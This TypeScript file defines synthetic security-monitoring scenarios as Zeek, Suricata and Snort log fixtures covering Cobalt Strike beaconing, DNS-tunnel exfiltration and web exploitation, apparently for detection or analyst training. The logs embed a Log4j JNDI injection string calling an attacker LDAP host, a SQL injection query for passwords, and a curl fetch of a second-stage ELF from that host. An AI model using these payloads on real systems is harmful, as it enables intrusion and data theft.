export interface ScenarioDefinition {
  id: string;
  name: string;
  description: string;
  rawChunks: Array<{ filename: string; content: string }>;
}

const BASE_EPOCH_SEC = 1796212800; // 2026-12-02T12:00:00Z

function tsSec(offsetSec: number): string {
  return (BASE_EPOCH_SEC + offsetSec).toFixed(6);
}

function tsIso(offsetSec: number): string {
  return new Date((BASE_EPOCH_SEC + offsetSec) * 1000).toISOString().replace('Z', '+0000');
}

function tsSnort(offsetSec: number): string {
  const d = new Date((BASE_EPOCH_SEC + offsetSec) * 1000);
  const mm = String(d.getUTCMonth() + 1).padStart(2, '0');
  const dd = String(d.getUTCDate()).padStart(2, '0');
  const hh = String(d.getUTCHours()).padStart(2, '0');
  const mi = String(d.getUTCMinutes()).padStart(2, '0');
  const ss = String(d.getUTCSeconds()).padStart(2, '0');
  return `${mm}/${dd}-${hh}:${mi}:${ss}.418290`;
}

export const NSM_SCENARIOS: ScenarioDefinition[] = [
  {
    id: 'scn-lateral-c2',
    name: 'Lateral Movement & C2 Beaconing',
    description:
      'Workstation 10.42.10.24 initiates SMB/WinRM lateral sweeps across 10.42.20.0/24 and establishes an HTTPS Cobalt Strike C2 beacon to 198.51.100.77.',
    rawChunks: [
      {
        filename: 'zeek_conn.log',
        content: [
          '#separator \\x09',
          '#set_separator\t,',
          '#empty_field\t(empty)',
          '#unset_field\t-',
          '#path\tconn',
          '#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tservice\tduration\torig_bytes\tresp_bytes\tconn_state\thistory',
          `${tsSec(12)}\tCYw1a82kL9xP01\t10.42.10.24\t51204\t198.51.100.77\t443\ttcp\tssl\t18.42\t4820\t28910\tSF\tShADadFf`,
          `${tsSec(72)}\tCYw1a82kL9xP02\t10.42.10.24\t51218\t198.51.100.77\t443\ttcp\tssl\t17.91\t4790\t28400\tSF\tShADadFf`,
          `${tsSec(132)}\tCYw1a82kL9xP03\t10.42.10.24\t51234\t198.51.100.77\t443\ttcp\tssl\t18.04\t4850\t29110\tSF\tShADadFf`,
          `${tsSec(155)}\tCYw1a82kL9xP04\t10.42.10.24\t51402\t10.42.20.11\t445\ttcp\tsmb\t1.24\t12840\t6420\tSF\tShADadFf`,
          `${tsSec(168)}\tCYw1a82kL9xP05\t10.42.10.24\t51409\t10.42.20.12\t445\ttcp\t-\t0.02\t0\t0\tREJ\tSr`,
          `${tsSec(174)}\tCYw1a82kL9xP06\t10.42.10.24\t51415\t10.42.20.15\t5985\ttcp\thttp\t3.65\t24190\t9840\tSF\tShADadFf`,
          `${tsSec(210)}\tCYw1a82kL9xP07\t10.42.10.18\t49811\t10.42.5.10\t53\tudp\tdns\t0.03\t74\t168\tSF\tDd`,
          `${tsSec(245)}\tCYw1a82kL9xP08\t10.42.10.31\t50412\t10.42.5.20\t443\ttcp\tssl\t0.85\t1420\t8820\tSF\tShADadFf`,
        ].join('\n'),
      },
      {
        filename: 'zeek_ssl.log',
        content: [
          '#separator \\x09',
          '#path\tssl',
          '#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tversion\tcipher\tserver_name\tja3\testablished',
          `${tsSec(12.2)}\tCYw1a82kL9xP01\t10.42.10.24\t51204\t198.51.100.77\t443\tTLSv12\tTLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256\tcdn-metrics-edge.example\t72a589da586844d7f0818ce684948eea\tT`,
          `${tsSec(245.1)}\tCYw1a82kL9xP08\t10.42.10.31\t50412\t10.42.5.20\t443\tTLSv13\tTLS_AES_256_GCM_SHA384\tintranet-portal.corp.local\tbd9f2a117c8122f3081a542f0123abcd\tT`,
        ].join('\n'),
      },
      {
        filename: 'zeek_notice.log',
        content: [
          '#separator \\x09',
          '#path\tnotice',
          '#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tnote\tmsg\tsub',
          `${tsSec(134)}\tCYw1a82kL9xP03\t10.42.10.24\t51234\t198.51.100.77\t443\ttcp\tSSL::JA3_C2_Match\tKnown Cobalt Strike Malleable C2 JA3 fingerprint matched\t72a589da586844d7f0818ce684948eea`,
          `${tsSec(170)}\tCYw1a82kL9xP05\t10.42.10.24\t51409\t10.42.20.12\t445\ttcp\tScan::Port_Scan\tInternal SMB port sweep across 10.42.20.0/24 subnet\t445/tcp`,
        ].join('\n'),
      },
      {
        filename: 'suricata_eve.json',
        content: [
          JSON.stringify({
            timestamp: tsIso(12.4),
            flow_id: 901244181,
            event_type: 'alert',
            src_ip: '10.42.10.24',
            src_port: 51204,
            dest_ip: '198.51.100.77',
            dest_port: 443,
            proto: 'TCP',
            app_proto: 'tls',
            alert: {
              action: 'allowed',
              gid: 1,
              signature_id: 2029041,
              rev: 4,
              signature: 'ET MALWARE Cobalt Strike Malleable C2 TLS Certificate Observed',
              category: 'A Network Trojan was detected',
              severity: 1,
            },
            tls: { sni: 'cdn-metrics-edge.example', version: 'TLS 1.2' },
          }),
          JSON.stringify({
            timestamp: tsIso(155.3),
            flow_id: 901244209,
            event_type: 'alert',
            src_ip: '10.42.10.24',
            src_port: 51402,
            dest_ip: '10.42.20.11',
            dest_port: 445,
            proto: 'TCP',
            app_proto: 'smb',
            alert: {
              action: 'allowed',
              gid: 1,
              signature_id: 2027758,
              rev: 2,
              signature: 'ET POLICY SMB2 Remote Admin Share Access (ADMIN$)',
              category: 'Potential Corporate Privacy Violation',
              severity: 2,
            },
          }),
          JSON.stringify({
            timestamp: tsIso(174.5),
            flow_id: 901244250,
            event_type: 'http',
            src_ip: '10.42.10.24',
            src_port: 51415,
            dest_ip: '10.42.20.15',
            dest_port: 5985,
            proto: 'TCP',
            app_proto: 'http',
            http: {
              hostname: '10.42.20.15',
              url: '/wsman',
              http_method: 'POST',
              status: 200,
              http_user_agent: 'Microsoft WinRM Client',
            },
          }),
        ].join('\n'),
      },
      {
        filename: 'snort_alert.fast',
        content: [
          `${tsSnort(12.5)}  [**] [1:2029041:4] ET MALWARE Cobalt Strike Beacon TLS Handshake [**] [Classification: A Network Trojan was detected] [Priority: 1] {TCP} 10.42.10.24:51204 -> 198.51.100.77:443`,
          `${tsSnort(155.4)}  [**] [1:2102465:7] GPL NETBIOS SMB-DS ADMIN$ share access [**] [Classification: Attempted Administrator Privilege Gain] [Priority: 1] {TCP} 10.42.10.24:51402 -> 10.42.20.11:445`,
          `${tsSnort(174.6)}  [**] [1:2031902:2] ET HUNTING WinRM Lateral Execution Request [**] [Classification: Potentially Bad Traffic] [Priority: 2] {TCP} 10.42.10.24:51415 -> 10.42.20.15:5985`,
        ].join('\n'),
      },
    ],
  },
  {
    id: 'scn-dns-exfil',
    name: 'DNS Tunneling & Exfiltration',
    description:
      'Internal host 10.42.14.88 dispatches high-entropy encoded TXT lookups toward rogue nameserver 192.0.2.155.',
    rawChunks: [
      {
        filename: 'zeek_dns.log',
        content: [
          '#separator \\x09',
          '#path\tdns',
          '#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tproto\tquery\tqtype_name\trcode_name\tanswers',
          `${tsSec(310)}\tCDns91kLm01\t10.42.14.88\t54812\t192.0.2.155\t53\tudp\t7b2275736572223a2261646d696e227d.exfil.ns-tunnel.example\tTXT\tNOERROR\t"ack-chunk-01"`,
          `${tsSec(318)}\tCDns91kLm02\t10.42.14.88\t54819\t192.0.2.155\t53\tudp\t636f6e666964656e7469616c2d6462.exfil.ns-tunnel.example\tTXT\tNOERROR\t"ack-chunk-02"`,
          `${tsSec(326)}\tCDns91kLm03\t10.42.14.88\t54825\t192.0.2.155\t53\tudp\t7365637265742d6b65792d626c6f62.exfil.ns-tunnel.example\tTXT\tNOERROR\t"ack-chunk-03"`,
          `${tsSec(340)}\tCDns91kLm04\t10.42.10.18\t61201\t10.42.5.10\t53\tudp\tupdates.ubuntu.com\tA\tNOERROR\t91.189.91.49`,
        ].join('\n'),
      },
      {
        filename: 'suricata_dns_eve.json',
        content: [
          JSON.stringify({
            timestamp: tsIso(310.2),
            flow_id: 901245011,
            event_type: 'alert',
            src_ip: '10.42.14.88',
            src_port: 54812,
            dest_ip: '192.0.2.155',
            dest_port: 53,
            proto: 'UDP',
            app_proto: 'dns',
            alert: {
              action: 'allowed',
              gid: 1,
              signature_id: 2027390,
              rev: 3,
              signature: 'ET DNS High Entropy Hex Subdomain Exfiltration Suspected',
              category: 'Attempted Information Leak',
              severity: 1,
            },
            dns: {
              type: 'query',
              rrname: '7b2275736572223a2261646d696e227d.exfil.ns-tunnel.example',
              rrtype: 'TXT',
            },
          }),
          JSON.stringify({
            timestamp: tsIso(318.2),
            flow_id: 901245019,
            event_type: 'anomaly',
            src_ip: '10.42.14.88',
            src_port: 54819,
            dest_ip: '192.0.2.155',
            dest_port: 53,
            proto: 'UDP',
            app_proto: 'dns',
            anomaly: {
              type: 'applayer',
              event: 'UNUSUAL_TXT_PAYLOAD_LENGTH',
            },
          }),
        ].join('\n'),
      },
      {
        filename: 'snort_dns_alert.json',
        content: [
          JSON.stringify({
            timestamp: tsIso(310.3),
            pkt_num: 48291,
            proto: 'UDP',
            gid: 1,
            sid: 2027390,
            rev: 3,
            msg: 'ET DNS Excessive Subdomain Label Length (DNS Tunneling)',
            class: 'Attempted Information Leak',
            priority: 1,
            src_ap: '10.42.14.88:54812',
            dst_ap: '192.0.2.155:53',
            action: 'alert',
            service: 'dns',
          }),
          JSON.stringify({
            timestamp: tsIso(326.3),
            pkt_num: 48314,
            proto: 'UDP',
            gid: 1,
            sid: 2033110,
            rev: 1,
            msg: 'ET POLICY Direct Outbound DNS Query Bypassing Internal Resolver',
            class: 'Policy Violation',
            priority: 2,
            src_ap: '10.42.14.88:54825',
            dst_ap: '192.0.2.155:53',
            action: 'alert',
            service: 'dns',
          }),
        ].join('\n'),
      },
    ],
  },
  {
    id: 'scn-web-exploit',
    name: 'Web Edge Exploitation & SSRF Probe',
    description:
      'External source 203.0.113.45 targets edge API server 172.16.4.10:8080 with JNDI injection, SQLi, and staged payload download.',
    rawChunks: [
      {
        filename: 'zeek_http.log',
        content: [
          '#separator \\x09',
          '#path\thttp',
          '#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\tmethod\thost\turi\tuser_agent\tstatus_code\trequest_body_len\tresponse_body_len',
          `${tsSec(420)}\tCHttp71xQz01\t203.0.113.45\t41208\t172.16.4.10\t8080\tGET\tapi.edge.corp\t/v1/auth?next=\${jndi:ldap://203.0.113.45:1389/Exploit}\tMozilla/5.0\t400\t0\t512`,
          `${tsSec(438)}\tCHttp71xQz02\t203.0.113.45\t41240\t172.16.4.10\t8080\tPOST\tapi.edge.corp\t/v1/search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--\tsqlmap/1.7\t500\t184\t2410`,
          `${tsSec(455)}\tCHttp71xQz03\t172.16.4.10\t59011\t203.0.113.45\t80\tGET\t203.0.113.45\t/stage2.elf\tcurl/8.4.0\t200\t0\t148200`,
        ].join('\n'),
      },
      {
        filename: 'suricata_web_eve.json',
        content: [
          JSON.stringify({
            timestamp: tsIso(420.1),
            flow_id: 901246100,
            event_type: 'alert',
            src_ip: '203.0.113.45',
            src_port: 41208,
            dest_ip: '172.16.4.10',
            dest_port: 8080,
            proto: 'TCP',
            app_proto: 'http',
            alert: {
              action: 'allowed',
              gid: 1,
              signature_id: 2034651,
              rev: 5,
              signature: 'ET EXPLOIT Apache Log4j RCE Attempt (JNDI LDAP URI)',
              category: 'Attempted User Privilege Gain',
              severity: 1,
            },
            http: {
              hostname: 'api.edge.corp',
              url: '/v1/auth?next=${jndi:ldap://203.0.113.45:1389/Exploit}',
              http_method: 'GET',
              status: 400,
            },
          }),
          JSON.stringify({
            timestamp: tsIso(438.1),
            flow_id: 901246118,
            event_type: 'alert',
            src_ip: '203.0.113.45',
            src_port: 41240,
            dest_ip: '172.16.4.10',
            dest_port: 8080,
            proto: 'TCP',
            app_proto: 'http',
            alert: {
              action: 'allowed',
              gid: 1,
              signature_id: 2010935,
              rev: 3,
              signature: 'ET WEB_SPECIFIC_APPS SQL Injection UNION SELECT Probe',
              category: 'Web Application Attack',
              severity: 2,
            },
          }),
          JSON.stringify({
            timestamp: tsIso(455.2),
            flow_id: 901246142,
            event_type: 'alert',
            src_ip: '172.16.4.10',
            src_port: 59011,
            dest_ip: '203.0.113.45',
            dest_port: 80,
            proto: 'TCP',
            app_proto: 'http',
            alert: {
              action: 'allowed',
              gid: 1,
              signature_id: 2026190,
              rev: 2,
              signature: 'ET MALWARE ELF Binary Download Over Cleartext HTTP',
              category: 'A Network Trojan was detected',
              severity: 1,
            },
          }),
        ].join('\n'),
      },
      {
        filename: 'snort_web.fast',
        content: [
          `${tsSnort(420.2)}  [**] [1:58722:3] SERVER-OTHER Apache Log4j JNDI RCE Attempt [**] [Classification: Attempted Administrator Privilege Gain] [Priority: 1] {TCP} 203.0.113.45:41208 -> 172.16.4.10:8080`,
          `${tsSnort(438.2)}  [**] [1:2010935:3] ET SCAN Sqlmap Automated SQLi User-Agent [**] [Classification: Web Application Attack] [Priority: 2] {TCP} 203.0.113.45:41240 -> 172.16.4.10:8080`,
        ].join('\n'),
      },
    ],
  },
];
